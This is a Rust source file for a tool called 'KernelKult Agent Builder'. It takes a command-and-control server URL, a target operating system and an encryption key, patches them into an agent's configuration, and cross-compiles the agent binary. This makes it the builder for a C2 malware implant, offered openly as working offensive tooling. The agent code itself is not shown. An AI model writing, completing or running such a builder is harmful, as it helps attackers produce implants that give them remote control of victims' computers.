mod config;
mod compiler;

use clap::Parser;
use std::path::Path;
use std::process;

/// KernelKult Agent Builder - Cross-compilation and configuration tool.
#[derive(Parser, Debug)]
#[command(name = "kernelkult-builder", version, about)]
struct Args {
    /// C2 Server URL (required)
    #[arg(long)]
    c2_url: String,

    /// Target platform: windows, linux, macos
    #[arg(long)]
    target: String,

    /// Encryption mode: aes or xor
    #[arg(long, default_value = "aes")]
    encryption: String,

    /// Encryption key (hex-encoded, 64 chars for AES-256)
    #[arg(long, default_value = "")]
    key: String,

    /// Output binary name (without extension)
    #[arg(long, default_value = "agent")]
    output: String,
}

fn main() {
    let args = Args::parse();

    println!("[*] KernelKult Builder");
    println!("[*] C2 URL:     {}", args.c2_url);
    println!("[*] Target:     {}", args.target);
    println!("[*] Encryption: {}", args.encryption);
    println!("[*] Output:     {}", args.output);

    // Resolve paths
    let builder_dir = std::env::current_dir().unwrap();
    let project_root = builder_dir.parent().unwrap_or(&builder_dir);
    let agent_dir = project_root.join("agent");
    let config_path = agent_dir.join("src/config.rs");

    if !agent_dir.exists() {
        eprintln!("[!] Agent directory not found: {}", agent_dir.display());
        process::exit(1);
    }

    // Generate encryption key if not provided
    let enc_key = if args.key.is_empty() {
        // Generate random 32-byte key as hex
        use std::time::{SystemTime, UNIX_EPOCH};
        let seed = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let key_bytes: Vec<u8> = (0..32).map(|i| ((seed >> (i % 16)) & 0xFF) as u8).collect();
        let hex_key: String = key_bytes.iter().map(|b| format!("{:02x}", b)).collect();
        println!("[+] Generated encryption key: {}", hex_key);
        hex_key
    } else {
        args.key.clone()
    };

    // Step 1: Patch agent config
    println!("[*] Patching agent configuration...");
    if let Err(e) = config::patch_config(
        config_path.to_str().unwrap(),
        &args.c2_url,
        &args.encryption,
        &enc_key,
    ) {
        eprintln!("[!] Config patch failed: {}", e);
        process::exit(1);
    }

    // Step 2: Compile agent
    let result = compiler::compile_agent(
        agent_dir.to_str().unwrap(),
        &args.target,
        &args.output,
    );

    // Step 3: Restore config placeholders
    println!("[*] Restoring config placeholders...");
    let _ = config::restore_config(config_path.to_str().unwrap());

    match result {
        Ok(path) => {
            println!("[+] Agent built successfully: {}", path);
        }
        Err(e) => {
            eprintln!("[!] Build failed: {}", e);
            process::exit(1);
        }
    }
}
